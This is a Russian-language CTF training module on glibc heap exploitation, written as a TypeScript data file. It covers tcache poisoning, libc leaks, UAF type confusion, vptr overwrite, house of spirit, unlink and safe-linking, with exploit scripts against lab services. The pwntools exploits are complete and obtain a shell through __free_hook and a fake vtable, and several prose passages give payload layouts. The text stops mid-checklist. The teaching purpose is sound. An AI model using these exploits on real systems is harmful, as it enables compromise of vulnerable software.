/**
 * Pwn Dojo p09 — «Куча: чанки, tcache, UAF, type confusion» (расширенная версия).
 * Разметка чанка glibc и request2size (почему malloc(24) = 32 байта), tcache:
 * LIFO/7 чанков/fd и полная runnable-симуляция tcache poisoning на «виртуальной куче»,
 * unsorted-лик, UAF/двойной malloc по произвольному адресу, vptr и vtable-подмена в C++,
 * house of spirit и unsafe unlink, safe-linking (XOR с адресом кучи — half-leak).
 * Материал: g14_heap, g15_heap_b, g16_uaf, g17_uaf_b, g18_alloc, g19_alloc_b (spbctf).
 */
import type { Module } from '@/data/types';

export const p09: Module = {
  id: 'p09',
  title: 'Куча: чанки, tcache, UAF',
  tagline: 'Куча — машина состояний: prev_size/size/флаги, tcache LIFO на 7 чанков, отравление fd, алиасинг структур через UAF, vptr в C++, safe-linking.',
  icon: 'Boxes',
  category: 'pwn',
  chapters: [
    {
      id: 'p09-ch1',
      title: 'Чанк: что malloc занимает на самом деле',
      summary: 'prev_size/size/флаги (PREV_INUSE), вывод request2size, почему malloc(24) = 32 байта и «полезный размер» из дампа.',
      blocks: [
        { type: 'p', text: 'Мотивация: malloc — не «выделить N байт», а управление **чанками** — блоками с заголовками, из которых аллокатор строит списки свободных и занятых кусков. Все атаки на кучу кружатся вокруг двух фактов: (1) заголовок чанка лежит **в памяти рядом с данными** — переполнив буфер, ты пишешь в заголовок соседа; (2) поля заголовка (size, fd) — это то, чем аллокатор управляет списками, — подделав их, ты подделываешь сами списки. Разберём разметку до последнего байта, потому что каждая квиз-задача (guess the size, bootcamp) спрашивает именно её.' },
        { type: 'code', title: 'Раскладка чанка glibc (x86-64)', lang: 'text', code: `      addr A                     addr A+8              addr A+16
  ┌──────────────────┬───────────────────┬───────────────────────────┐
  │ prev_size   (8)  │ size + флаги (8)  │  данные пользователя ...   │
  └──────────────────┴───────────────────┴───────────────────────────┘
        ↑                    ↑                        ↑
  размер ПРЕДЫДУЩЕГО   размер ЭТОГО чанка,       malloc вернул A+16,
  чанка (нужна только  кратно 16; младшие     но «пользовательский» указатель
  когда предыдущий     3 бита — флаги:          указывает на данные, не на заголовок
  СВОБОДЕН)            1 = PREV_INUSE,
                       2 = IS_MMAPPED,
                       4 = NON_MAIN_ARENA
Важно: prev_size чанка может ПЕРЕКРЫВАТЬСЯ с данными предыдущего —
это не отдельные 8 байтов, а «хвост» соседа, пока сосед занят (PREV_INUSE=1).` },
        { type: 'p', text: '**Вывод формулы размера.** Пользователь попросил `req` байтов. Аллокатор обязан хранить минимум поле `size` (8 байт) **сразу перед** данными. Поле `prev_size` отдельной памяти не требует: пока предыдущий чанк занят (что почти всегда), его данные продолжаются вплоть до нашего поля `size` — значит на запрос доступно `chunk_size - 8` байтов данных. Отсюда: `chunk_size = align16(req + 8)` — добавили 8 под size и выровняли на 16 (все размеры чанков кратны 16, иначе флаги в младших битах не влезут). Нижняя граница — 0x20: минимальный чанк должен вместить два указателя (fd/bk) для списков свободных. Проверим на `malloc(24)`: `24 + 8 = 32`, `align16(32) = 32` — чанк `0x20`, а **полезных** байтов `0x20 - 8 = 24` — ровно запрос. `malloc(25)`: `25 + 8 = 33` → `align16` → `48` — скачок на целый размер, и это не «потрачено впустую», а фундамент: зазор в один байт меняет бин, в который free положит чанк.' },
        { type: 'code', title: 'Калькулятор: request2size, флаги, полезный размер', lang: 'python', runnable: true, code: `# ЧТО ДЕЛАЕТ: считает чанк по запросу, разбирает size_field дампа на размер/флаги/полезные байты.
# ОЖИДАЕМЫЙ ВЫВОД: таблица request -> chunk, разбор 0x91: чанк 0x90, PREV_INUSE=1, полезных 136.
def request2size(req):
    """Сколько байтов займёт чанк malloc(req): align16(req+8), минимум 0x20."""
    return max(32, (req + 8 + 15) & ~15)

print("request -> chunk (size_field с PREV_INUSE):")
for req in (1, 8, 24, 25, 0x18, 0x19, 0x88, 0x410):
    cs = request2size(req)
    print(f"  malloc({req:#05x}) -> чанк {cs:#04x}, size_field = {cs | 1:#04x}")

# Чтение дампа: дан size_field -> что реально известно?
size_field = 0x91                      # так выглядит в памяти
chunk_size = size_field & ~0x7         # маскируем ВСЕ флаги (3 младших бита)
flags = size_field & 0x7
print(f"size_field {size_field:#x}: чанк {chunk_size:#x}, флаги {flags:#04b}")
print(f"  PREV_INUSE = {flags & 1}  -> предыдущий {'занят' if flags & 1 else 'СВОБОДЕН (коалесция!)'}")
print(f"  IS_MMAPPED = {flags >> 1 & 1}, NON_MAIN_ARENA = {flags >> 2 & 1}")
usable = chunk_size - 8                # 8 = поле size СЛЕДУЮЩЕГО чанка в наше распоряжение
print(f"  полезных байтов для данных: {usable} (десятично!)")
# и обратная задача квиза: «какой запрос дал чанк 0x90?» -> usable = 0x88 = 136` },
        { type: 'callout', variant: 'tip', title: 'Правило счёта для квиз-задач', text: '«Сколько займёт malloc(N)?» → `request2size(N)` с флагом: ответ как size_field, то есть `| 1`. «В дампе size_field = 0xXX, сколько полезных байтов?» → `(size_field & ~0xf) - 8`, **десятичным числом**. Всегда маскируй флаги `& ~0x7` перед чтением размера: в tasks seasons спрятана ошибка «читают 0x91 как размер 145». Реальные задачи сезона: guess the size — только на malloc-раундах, ответ 8 байтов LE; Bootcamp — по дампу.' },
        {
          type: 'callout',
          variant: 'info',
          title: 'Примечания к главе',
          text: '**guess the size** (порт 11800) — 42 вопроса, только на malloc-раундах, ответ — 8 байтов little-endian. • **Bootcamp** (порт 11736) — вопросы по дампу кучи. • **типовая ошибка** — читать `0x91` как размер 145: всегда маскируй флаги `& ~0x7`.',
        },
      ],
    },
    {
      id: 'p09-ch2',
      title: 'tcache: LIFO-список и отравление fd',
      summary: 'Per-thread freelist: 7 чанков на размер, fd = следующий свободный. Полная симуляция poisoning: как подмена fd даёт второй malloc по произвольному адресу.',
      blocks: [
        { type: 'p', text: 'Аналогия из жизни: куча — **библиотека с очередью в читальный зал**. malloc — получить книгу: библиотекарь отдаёт верхнюю с полки возвратов; free — сдать книгу обратно на полку. У каждой сданной книги на обложке приклеена записка **fd**: «следующая свободная полка — такая-то» — из таких записок и состоит free-лист, односвязная цепочка свободных чанков. Библиотекарь (malloc) при выдаче читает только верхнюю записку и полностью ей доверяет: никакого контроля, куда указывает «следующая полка». UAF-запись в свободный чанк — это подклеить к уже сданной книге свою записку: следующая «выдача» вернёт не место в куче, а любой адрес, который ты вписал. Это и есть tcache poisoning.' },
        { type: 'p', text: 'Механика tcache (glibc 2.26+): для каждого размера чанка — свой односвязный список максимум на **7** чанков, per-thread (без локов — потому и быстрый). `free` вставляет чанк **в голову**: `chunk->fd = старая_голова; голова = chunk`. `malloc` забирает голову: `вернуть голову; голова = head->fd`. Это чистый LIFO, и всё состояние живёт в самих чанках: поле **fd** — первые 8 байтов пользовательских данных свободного чанка. Отсюда вся сила и вся уязвимость: если ты можешь записать в свободный чанк (UAF-редактирование, переполнение из соседа) — ты переписываешь fd, то есть **редактируешь список, которым управляет malloc**. Подменил fd на адрес X → после двух malloc второй вернёт X. Это и есть tcache poisoning — главный инструмент heap-пвна на glibc 2.26–2.31.' },
        { type: 'p', text: 'Free-лист по шагам, до симуляции. Пусть бин размера 0x20 пуст. (1) `free(b)`: аллокатор пишет в первые 8 байтов данных чанка b значение fd = текущая голова бина (NULL) и назначает b головой. (2) `free(a)`: a.fd = b — прошлая голова; голова = a. Список `a -> b -> NULL` целиком живёт в самих чанках, отдельной структуры нет. (3) `malloc`: отдать голову a и сделать новой головой `a.fd`, то есть b. Обрати внимание: malloc не проверяет fd вообще — он верит памяти чанка. Значит, единственная сущность, которой управляет запись в свободный чанк, — это fd, то есть «кто следующий». Ниже — симуляция ровно этих трёх шагов плюс подмена fd.' },
        { type: 'code', title: 'Виртуальная куча: tcache poisoning шаг за шагом', lang: 'python', runnable: true, code: `# ЧТО ДЕЛАЕТ: моделирует LIFO tcache и poisoning — подмена fd через UAF-запись в свободный чанк.
# ОЖИДАЕМЫЙ ВЫВОД: шаг 1 — LIFO возврат a, b; шаг 2 — второй malloc вернул TARGET: True.
import struct

def p64(x):
    return struct.pack("<Q", x)

class VHeap:
    """Минимальная модель tcache: чанки в dict, бинны по размерам, fd в данных."""
    def __init__(self, base=0x1000):
        self.top = base
        self.mem = {}                 # addr -> {"size": int, "fd": int | None}
        self.tcache = {}              # размер -> адрес головы
        self.count = {}               # размер -> сколько чанков в бине

    def malloc(self, req):
        cs = max(32, (req + 8 + 15) & ~15)
        if self.tcache.get(cs):
            head = self.tcache[cs]
            self.mem.setdefault(head, {"size": cs, "fd": None})   # подменённый адрес — «виртуальный» чанк
            self.tcache[cs] = self.mem[head]["fd"]   # fd может быть ПОДМЕНЁН
            self.count[cs] -= 1
            nxt = self.tcache[cs]
            print(f"    malloc({req:#x}): tcache hit -> {head:#x}, head теперь "
                  f"{nxt:#x}" if nxt else f"    malloc({req:#x}): tcache hit -> {head:#x}, бин пуст")
            return head
        addr = self.top
        self.top += cs
        self.mem[addr] = {"size": cs | 1, "fd": None}
        print(f"    malloc({req:#x}): свежий чанк {addr:#x} (size {cs | 1:#x})")
        return addr

    def free(self, addr):
        cs = self.mem[addr]["size"] & ~0x7
        self.mem[addr]["fd"] = self.tcache.get(cs)   # fd = старая голова (NULL, если пусто)
        self.tcache[cs] = addr
        self.count[cs] = self.count.get(cs, 0) + 1
        print(f"    free({addr:#x}): tcache[{cs:#x}], fd = "
              f"{self.mem[addr]['fd']:#x}" if self.mem[addr]["fd"] is not None else
              f"    free({addr:#x}): tcache[{cs:#x}], fd = NULL")

    def uaf_write(self, addr, data):
        """Приложение не обнулило указатель: пишем в свободный чанк."""
        self.mem[addr]["fd"] = struct.unpack("<Q", data[:8])[0]   # fd = первые 8 байтов данных!
        print(f"    UAF-запись в {addr:#x}: fd подменён на {self.mem[addr]['fd']:#x}")

h = VHeap()
print("== шаг 1: обычный LIFO ==")
a = h.malloc(0x18); b = h.malloc(0x18)            # 0x1000, 0x1020
h.free(b); h.free(a)                              # head: a -> b -> NULL
print("    порядок возврата malloc:", hex(h.malloc(0x18)), hex(h.malloc(0x18)), "(a, b — LIFO)")

print("== шаг 2: poisoning ==")
a = h.malloc(0x18); b = h.malloc(0x18)
TARGET = 0x7ffff7eeb000                           # условный __free_hook (адрес libc)
h.free(b); h.free(a)                              # head: a -> b
h.uaf_write(a, p64(TARGET))                       # fd головы a теперь указывает на TARGET
m1 = h.malloc(0x18)                               # отдаёт a; head = a.fd = TARGET
m2 = h.malloc(0x18)                               # отдаёт TARGET!
print(f"    malloc вернул: {m1:#x}, затем {m2:#x} -> это ЦЕЛЬ: {m2 == TARGET}")
# второй malloc по адресу цели = произвольная запись: write(m2, system) -> __free_hook` },
        { type: 'p', text: 'Числовой прогон: чанки легли на `0x1000` и `0x1020`; после `free(b); free(a)` бин `0x20`: голова `0x1000`, её fd = `0x1020`. Подмена fd головы на `0x7ffff7eeb000` ломает инвариант «бин содержит только валидные чанки» — malloc ему не проверяет ничего, кроме размера. Первый malloc честно отдаёт голову `0x1000` и делает `head = fd` = цель; второй malloc отдаёт **саму цель**. Всё. Ограничения реального glibc: в бине должно быть место (≤7), цель выровнена на 16 (в 2.32+ ещё и проверка), и на целевом адресе при следующем `free` проверяется поле key — но для записи достаточно одного malloc по цели.' },
        { type: 'callout', variant: 'warn', title: 'Что нужно для отравления на практике', text: 'Примитив записи в **свободный** чанк: это либо UAF (edit после free — задача leak and pwn!), либо heap overflow из соседа (leak and pwn 2! — там редактирование отключено, но `alloc(size, name_len)` пишет больше буфера и перетирает fd соседа, сохраняя его size-поле). Без libc-лика цель `__free_hook` неизвестна — сначала unsorted-лик (ch3). Ключевое поле tcache (2.29+) защищает от double free, но не от отравления.' },
        {
          type: 'callout',
          variant: 'info',
          title: 'Примечания к главе',
          text: '**leak and pwn!** (порт 11803) — UAF edit → poisoning → `__free_hook`; полный разбор — ch3. • **leak and pwn 2!** (порт 11804) — переполнение через `name_len`, size-филд соседа сохранить. • **TARGET `0x7ffff7eeb000`** — условный `__free_hook` из ликнутой libc. • **лимит 7 чанков на бин** — реальное ограничение tcache.',
        },
      ],
    },
    {
      id: 'p09-ch3',
      title: 'Leak libc и полный разбор: UAF → __free_hook → system',
      summary: 'Unsorted bin отдаёт main_arena+0x60; разбор «leak and pwn!» и вариант через переполнение.',
      blocks: [
        { type: 'p', text: 'Чанки больше `0x408` после free идут не в tcache (или после его заполнения), а в **unsorted bin** — двусвязный список у `main_arena` в libc. У freshly-freed чанка fd и bk указывают на `&bins[0]` структуры arena: это libc-адрес формы `main_arena + 0x60`. Если приложение позволяет `show` свободного чанка (UAF-чтение), ты печатаешь libc-адрес, не имея ни переполнения, ни ROP: `base = leak - (main_arena + 0x60)`. Обязательная проверка: `base & 0xfff == 0`. Оффсет `main_arena` зависит от сборки libc — в ubuntu-2.31 задач сезона это `0x1ebb80`; сверяй по данной в задаче libc, а не по памяти.' },
        { type: 'sub', text: 'Разбор: leak and pwn! — UAF → __free_hook → system' },
        { type: 'code', title: 'leak and pwn!: полный эксплойт (pwntools)', lang: 'python', runnable: false, code: `# ЧТО ДЕЛАЕТ: четырёхшаговый heap-эксплойт — unsorted-лик, poisoning fd, запись system в __free_hook, триггер.
# ОЖИДАЕМЫЙ ВЫВОД: libc base с нулевыми младшими 12 битами, затем шелл (см. шаги 1-4).
# glibc 2.31. Меню: alloc(size, data), show(idx), free(idx), edit(idx) <= 16 байт.
# Баг: free НЕ обнуляет array[idx] -> UAF и на чтение (leak), и на запись (poison).
from pwn import *

MAIN_ARENA, FREE_HOOK, SYSTEM = 0x1ebb80, 0x1eeb28, 0x55410   # оффсеты libc-2.31
io = remote("109.233.56.90", 11803)

def alloc(size, data): menu(1); send_size(size); io.send(data + b"\\n")
def show(idx): menu(2); pick(idx); return io.recvline()
def free(idx): menu(3); pick(idx)
def edit(idx, data): menu(4); pick(idx); io.send(data + b"\\n")

# 1) LEAK: большой чанк -> unsorted -> fd = main_arena+0x60
alloc(0x500, b"A")                    # slot0
alloc(0x500, b"B")                    # slot1 - guard (не даст соседям слиться)
free(0)
leak = u64(show(0).strip().ljust(8, b"\\0"))       # show СВОБОДНОГО чанка
libc = leak - 0x60 - MAIN_ARENA
assert libc & 0xfff == 0, "плохой leak"
log.info("libc base: %#x", libc)

# 2) POISON: два 0x90-чанка, free обоих, edit головы -> fd = __free_hook
alloc(0x80, b"D"); alloc(0x80, b"E")
free(2); free(3)                      # head E -> D
edit(3, p64(libc + FREE_HOOK))        # UAF-запись: fd головы E подменён

# 3) ALLOC: два malloc — второй возвращает __free_hook, пишем туда system
alloc(0x80, b"x")                     # отдаёт E; head = __free_hook
alloc(0x80, p64(libc + SYSTEM))       # __free_hook = system

# 4) TRIGGER: любой чанк с "/bin/sh" и free по нему
alloc(0x80, b"/bin/sh\\0")
free(6)                               # free("/bin/sh") = system("/bin/sh") -> шелл
io.sendline(b"cat /flag.txt")         #   spbctf{REDACTED}` },
        { type: 'list', items: [
          '**Почему guard-чанк B**: без него сосед слева/справа мог бы слиться с освобождённым (коалесция) и unsorted-указатель уехал бы внутрь соседа — лик бы не напечатался.',
          '**Почему 0x80 для атаки, а 0x500 для лика**: tcache вмещает 7 чанков — маленькие чанки уходят в tcache (fd = следующий чанк кучи, а не libc); чанк > 0x408 идёт в unsorted мимо tcache → libc-адрес сразу.',
          '**Проверка 0x0a**: `system`-адрес не должен содержать `\\n` (иначе fgets/sendline обрежет) — при плохом байте просто перезапусти (ASLR другой).',
        ] },
        { type: 'p', text: 'Вариант без edit — **leak and pwn 2!**: функция редактирования отключена, но `alloc(size, name_len)` пишет `name_len` байтов без привязки к размеру чанка — переполнение. Схема та же, только fd соседа перетирается из **занятого** чанка слева: `alloc(0x80, payload)` с payload = `X*0x80 + p64(0) + p64(0x91) + p64(__free_hook)` — 0x80 данных, затем prev_size и **нетронутый** size-филд соседа (`0x91` — обязательно сохранить!), затем подменённый fd. Аллокатор не замечает подделки — и три malloc отдают цель, как выше. Флаг: `spbctf{REDACTED}`.' },
        { type: 'callout', variant: 'tip', title: 'leak and write — короткий путь', text: 'Если у задачи есть **легальный** write-what-where (opt4: `scanf("%llx")` дважды), heap-отравление не нужно вовсе: unsorted-лик даёт libc-базу, а запись кладёт `system` в `__free_hook` напрямую. Всегда проверяй меню на готовый WWW-примитив, прежде чем строить poisoning: `spbctf{REDACTED}`. И обратный урок — leak and write2: `size <= 0` пропускает чтение данных, но show печатает fd/bk unsorted-чанка — дыра в параметре создаёт лик без всякого UAF.' },
        {
          type: 'callout',
          variant: 'info',
          title: 'Примечания к главе',
          text: '**leak and pwn!** (порт 11803) — `MAIN_ARENA 0x1ebb80`, `FREE_HOOK 0x1eeb28`, `SYSTEM 0x55410` (оффсеты libc-2.31). • **leak and pwn 2!** (порт 11804) — fd соседа перетирается из занятого чанка. • **leak and write** (порт 11801) — легальный WWW через `scanf("%llx")`. • **leak and write2** (порт 11802) — `size <= 0` создаёт лик fd/bk.',
        },
      ],
    },
    {
      id: 'p09-ch4',
      title: 'UAF-алиасинг, type confusion и vptr',
      summary: 'Реюз чанка другой структурой: Liberal Executor, Wishlist, Confusion Hall, PWN me!; подмена vptr в C++ (heap_vptr).',
      blocks: [
        { type: 'p', text: '**UAF** — не всегда «пишем в fd». Самая частая форма на задачах с исходниками: `free(obj)` не обнуляет слот массива, а следующий `malloc` **того же размера** возвращает тот же чанк под другую структуру. Поля старой структуры теперь интерпретируются полями новой — алиасинг. Разбор Liberal Executor (mc3): executor `{void (*run)(char*); char command[...]}` и namesayer `{char firstName[...]; char lastName[...]}` — оба 0x30-чанка. Освобождаем executor (слот жив!), создаём namesayer в том же чанке, `firstName` пишем `sh` — запись легла в `executor->command`; команда `x` запускает `system(command)` → шелл. Никакого отравления — чистое совпадение типов и размеров.' },
        { type: 'p', text: '**Wishlist** (mc5): GDPR-опция освобождает user-структуру (0x60), но глобальный `LOGGED_IN_USER` висит. Строка wish идёт в `malloc(strlen+1)` — wish из 72–87 байтов попадает в освобождённый чанк пользователя, и байты 64–68 перетирают поле `level`: кладём `0x13371337` — приложение считает нас мега-админом и печатает чужие wishes, включая флаговый → `spbctf{REDACTED}`. **Just2Free** (mc6): double free делает `STROCHKEE[0] == STROCHKEE[3]` — два слота указывают на один чанк, редактирование через один читается через другой. **Confusion Hall** (mc1) — type confusion без free вообще: числа и строки живут в одном массиве `OBJECTS[]`; `add_number` сохраняет контролируемое u64, а `show_str` читает **то же поле** как `char*`: добавляем число = адрес `FLAG` (non-PIE глобал 0x602120) — show печатает флаг.' },
        { type: 'p', text: '**PWN me!** (uaf1) — самый чистый пример: string-структура `{char* data; u64 len}` и int-структура `{u64 val; void(*fn)()}` оба `malloc(0x10)`. `edit_int` пишет в поле, которое string-структура читает как **указатель data** → `print_string_info` = произвольное чтение; а `print_int` делает `rdi = [A]; call [A+8]` — произвольный вызов. Плюс `remove_*` не чистит слоты → tcache-poisoning в придачу. Мораль: массив объектов **одного размера с разными типами** — это произвольное чтение + произвольный вызов из одного бага.' },
        { type: 'p', text: '**vptr в C++.** Объект класса с виртуальными методами начинается с vptr (8 байт сразу после заголовка чанка) — указателя на vtable, таблицу адресов виртуальных методов в .rodata. Вызов `obj->virt()` компилируется в `call [vptr + 8*idx]`. Переполнил соседний буфер в vptr → объект зовёт **твои** адреса. Разбор heap_vptr: `Student s1, s2` в куче подряд; `scanf("%s", s1+8)` без границы — переполняем через s1 в s2. Промпт даёт `printf("%p %p %p", s1, s2, main)` — heap- и PIE-базы. Пейлоад: `p64(Shell) + A*0x18 + p64(0x31) + p64(s1+8)` — `Shell` (Student::Shell → system("sh")) лежит на s1+8 как fake-vtable[0], `0x31` — сохранённый size-филд s2, `s1+8` — новый vptr s2. Вызов любого виртуального метода s2 → `call [s1+8]` = Shell.' },
        { type: 'sub', text: 'Разбор: heap_vptr — подмена vptr в C++' },
        { type: 'code', title: 'heap_vptr: сборка пейлоада с проверкой символов (pwntools)', lang: 'python', runnable: false, code: `# ЧТО ДЕЛАЕТ: строит fake vtable в s1 и подменяет vptr s2 — виртуальный вызов уходит в Shell.
# ОЖИДАЕМЫЙ ВЫВОД: pie base и shell из промпта; при whitespace в пейлоаде — перезапуск (ASLR).
# Адреса из промпта: s1, s2, main. MAIN_OFF=0x11c9, SHELL_OFF=0x118a.
from pwn import *
import re, time

io = remote("109.233.56.90", 11580)
io.recvline()
vals = re.findall(rb"0x[0-9a-f]+", io.recvline())
s1, s2, main = (int(v, 16) for v in vals[:3])
base = main - 0x11c9
shell = base + 0x118a                       # Student::Shell -> system("sh")

# [s1+8:] fake vtable[0]=shell | 0x18 байт имени | size-филд s2 (НЕ трогать!) | vptr s2
payload = p64(shell) + b"A" * 0x18 + p64(0x31) + p64(s1 + 8)
if any(c in payload for c in b" \\t\\n\\v\\f\\r"):   # scanf("%s") режет по whitespace
    io.close(); raise SystemExit("whitespace в пейлоаде — перезапуск (ASLR)")
io.sendline(payload)
time.sleep(0.5)
io.sendline(b"cat flag.txt /flag* 2>/dev/null")   # виртуальный вызов s2 = Shell()` },
        { type: 'table', head: ['Техника', 'Баг-предпосылка', 'Результат (задачи сезона)'], rows: [
          ['UAF-реюз чанка', 'free не обнуляет слот', 'алиасинг структур: mc3 Liberal Executor, mc5 Wishlist'],
          ['double free', 'free(A) дважды', 'два слота на один чанк: Just2Free'],
          ['type confusion', 'один массив объектов разных типов', 'произвольное чтение/вызов: mc1, uaf1'],
          ['fake chunk в data', 'переполнение в заголовок соседа', 'heap0: 0x21-заголовок + указатель winner'],
          ['vptr-подмена', 'переполнение через объект C++', 'heap_vptr: fake vtable → system("sh")'],
        ] },
        {
          type: 'callout',
          variant: 'info',
          title: 'Примечания к главе',
          text: '**Liberal Executor** (mc3, порт 11727), **Wishlist** (mc5, 11729), **Just2Free** (mc6, 11730), **Confusion Hall** (mc1, 11725), **PWN me!** (uaf1, 11721) — задачи алиасинга и type confusion. • **heap0** (порт 11750) — fake заголовок `0x21` + указатель winner в данных. • **heap_vptr** (порт 11580) — `MAIN_OFF = 0x11c9`, `SHELL_OFF = 0x118a`, fake vtable на `s1+8`.',
        },
      ],
    },
    {
      id: 'p09-ch5',
      title: 'House of spirit и unsafe unlink',
      summary: 'Поддельный чанк в контролируемой памяти и классическая атака на двусвязный список — механика и разборы fake_spirt/ulnk.',
      blocks: [
        { type: 'sub', text: 'Разбор: fake_spirt — поддельный чанк на стеке' },
        { type: 'p', text: '**House of spirit**: free() проверяет только size-филд по адресу «чанка» — подделай валидный заголовок в **контролируемой** памяти (свой буфер на стеке), и free отправит её в tcache как честный чанк. Следующий malloc того же размера вернёт указатель **внутрь твоего буфера** — дальше обычное переполнение/запись там, куда аллокатор сам привёл указатель. Разбор fake_spirt: `read(0, buf, 0x50)` — на стеке пишем fake size `0x41` на buf+0x10; `free(buf+0x10)` — стековый адрес в tcache[0x40]; `malloc(0x30)` возвращает buf+0x10; `fgets(q, 0x239)` в этот чанк — стековый оверфлоу поверх saved RIP. Лик: `printf("fake spirt %s", p)` печатает fd освобождённого 0x410-чанка = `main_arena+0x60` → libc. Флаг: `spbctf{REDACTED}`. Варианты simple fake/simple fake2 — тот же трюк, fake-чанк в .bss (size `0x51`), edit пишет `0x81` в 0x80-чанк → LSB заголовка → fake в bss.' },
        { type: 'sub', text: 'Разбор: ulnk — запись через unlink' },
        { type: 'p', text: '**Unsafe unlink**: маленькие чанки живут в двусвязных списках (fd/bk) большой арены; при коалесции `free` делает `FD->bk = BK; BK->fd = FD` — записывает **по адресам из fd/bk**. Если fd/bk контролируются (переполнением), получаем запись: `*(fd + 0x10) = bk; *(bk + 0x18) = fd` (смещения под проверки `fd->bk == P && bk->fd == P`). Классический обход проверок: fd = bk = `&ptr - 0x10/0x18`, где ptr — указатель на наш узел в .bss: тогда обе записи легают в предсказуемое место и `ptr` перезаписывается на адрес соседа — получаем указатель на произвольную область внутри структуры. Разбор ulnk: переполнение 0x80 в 0x50-чанк перетирает fd/bk соседа; после unlink записи ложатся в .bss-таблицу указателей — дальше стандартное WWW. Проверки unlink в современном glibc жёсткие (size-согласованность, `chunksize(P) != PREV_INUSE`), поэтому на 2.31 это техника «для заранее подготовленного списка», но разбор полезен как чтение кода аллокатора.' },
        { type: 'callout', variant: 'warn', title: 'Когда какую технику выбирать', text: 'Схема выбора: есть edit свободного чанка → tcache poisoning (ch2). Есть только переполнение → poisoning через fd соседа с сохранением size (ch3, mc5) или unlink, если цель — список. Есть free() по контролируемому адресу/буферу → house of spirit. Есть show свободного большого чанка → unsorted-лик. Есть массив объектов разных типов → type confusion (ch4). Начинай с меню: alloc/free/edit/show — и каждый пункт спрашивай «что он не проверяет».' },
        {
          type: 'callout',
          variant: 'info',
          title: 'Примечания к главе',
          text: '**fake_spirt** (порт 11731) — fake size `0x41` на `buf+0x10`, стековый чанк в `tcache[0x40]`, оверфлоу через `fgets`; лик `main_arena+0x60`. • **simple fake / simple fake2** — fake-чанк в .bss (size `0x51`, запись `0x81` в `0x80`-чанк). • **ulnk** (порт 11807) — unlink-записи в .bss-таблицу указателей → стандартное WWW. • **выбор техники по примитивам** — callout выше.',
        },
      ],
    },
    {
      id: 'p09-ch6',
      title: 'Safe-linking и защиты: что меняется в свежих glibc',
      summary: 'fd = (addr >> 12) XOR next с 2.32: почему половина адреса кучи утекает сама и как это чинится; чеклист heap-задачи.',
      blocks: [
        { type: 'p', text: '**Safe-linking** (glibc 2.32+) шифрует fd свободного tcache-чанка: `stored_fd = (chunk_addr >> 12) ^ next_addr`. Протектор — старшие 52 бита **адреса самого чанка**: при ASLR кучи без её базы fd выглядит мусором, и наивный poison (записать чистый адрес цели) даёт malloc мусор. Механика расшифровки при malloc: `next = stored_fd ^ (head_addr >> 12)` — аллокатор сам знает адрес головы. Что это ломает и что нет: UAF-запись осталась, но теперь для отравления нужно знать `chunk_addr >> 12` — базу кучи с точностью до страницы.' },
        { type: 'code', title: 'Safe-linking: half-leak и починенное отравление', lang: 'python', runnable: true, code: `# ЧТО ДЕЛАЕТ: показывает шифрование fd, half-leak базы кучи и корректный poison против 2.32+.
# ОЖИДАЕМЫЙ ВЫВОД: fd(B) = старшие 52 бита heap, расшифровка fd(A) = B, наивный poison = мусор, правильный = TARGET.
def sl_encrypt(chunk_addr, next_addr):
    return (chunk_addr >> 12) ^ next_addr

def sl_decrypt(stored_fd, chunk_addr):
    return stored_fd ^ (chunk_addr >> 12)

heap = 0x555555554000                     # база кучи (page-aligned)
A = heap + 0x2a0                          # чанк A
B = heap + 0x2c0                          # чанк B

print("== free(A); free(B): что лежит в fd ==")
fd_B = sl_encrypt(B, 0)                   # B свободен первым: next = NULL
print(f"  fd(B) = {B:#x} >> 12 ^ 0 = {fd_B:#x}  <- ЭТО half-leak: старшие 52 бита heap!")
print(f"  восстановление: fd_B << 12 = {fd_B << 12:#x} (низ {heap & 0xfff:#x} известен: page-aligned)")
heap_recovered = fd_B << 12
print("  база восстановлена без всякого leak-примитива:", hex(heap_recovered))

print("== fd(A): next = B ==")
fd_A = sl_encrypt(A, B)
print(f"  fd(A) = {A:#x} >> 12 ^ {B:#x} = {fd_A:#x}")
print("  расшифровка аллокатором:", hex(sl_decrypt(fd_A, A)), "(= B:", sl_decrypt(fd_A, A) == B, ")")

print("== poisoning против safe-linking ==")
TARGET = 0x7ffff7eeb000                   # __free_hook
naive = TARGET                            # наивный: пишем чистый адрес
print(f"  наивный fd -> malloc увидит {sl_decrypt(naive, A):#x} (мусор)")
poison = sl_encrypt(A, TARGET)            # правильно: XOR с протектором СВОЕГО адреса
print(f"  отравленный fd {poison:#x} -> malloc увидит {sl_decrypt(poison, A):#x} (= TARGET:",
      sl_decrypt(poison, A) == TARGET, ")")
print("  вывод: UAF-запись осталась, но требует знания heap-базы — а half-leak её даёт сам")` },
        { type: 'p', text: 'Прогони и прочитай: **half-leak** — первое освобождение в бине шифрует NULL, и протектор остаётся голым: `fd = addr >> 12`. Печать свободного чанка (show) отдаёт старшие 52 бита адреса кучи; младшие 12 известны — база кучи page-aligned, а смещения внутри страницы детерминированы раскладкой чанков. То есть safe-linking **не прячет базу кучи от show-UAF** — он ломает только «глухие» атаки, где heap-адрес не утекал вовсе. Отравление против 2.32+ строится так: получил half-leak → восстановил heap → записал `fd = (addr >> 12) ^ TARGET`.' },
        { type: 'list', items: [
          '**tcache key (2.29+)**: вторые 8 байтов данных свободного чанка — указатель на структуру tcache; при free проверяется «этот чанк уже в бине?» → double free ловится (обход: правка key или free другого размера между двумя free).',
          '**__free_hook/__malloc_hook удалены (2.34+)**: цели отравления переехали на FSOP (структура stdout-FILE), exit-хендлеры (`__exit_funcs` с mangled-указателями), `stdout`-указатели в .bss.',
          '**проверка выравнивания цели (2.32+)**: malloc от tcache требует `addr & 0xf == 0` — не выбирай цель со смещением внутри qword-а.',
          '**safe-linking (2.32+)**: см. выше — полечил half-leak, иначе poison мусорный.',
          '**что не изменилось**: request2size, PREV_INUSE, unsorted-лик (fd/bk арены не шифруются вообще — libc-лик жив), UAF-алиасинг структур, vptr-подмена.',
        ] },
        { type: 'list', ordered: true, items: [
          '**checksec + версия libc**: дана ли libc в задаче? 2.31 (сезон) или 2.32+ — решает вид отравления и цели.',
          '**меню**: alloc/free/edit/show и их ограничения (размеры, количество, bounds). Каждый пункт — кандидат в баг.',
          '**баг**: free без обнуления? edit без границ? size <= 0? знаковый индекс? переполнение через name_len?',
          '**лик**: unsorted (0x500-чанки, main_arena+0x60) для libc; show свободного tcache-чанка для heap (plain fd или safe-linking half-leak). Проверка `base & 0xfff == 0`.',
          '**запись**: poisoning fd (UAF или overflow с сохранением size-филда) → второй malloc по цели → __free_hook/stdout/FIO.',
          '**триггер**: free("/bin/sh") при __free_hook=system; vptr-подмена → виртуальный вызов; алиасинг → запись в чужое поле.',
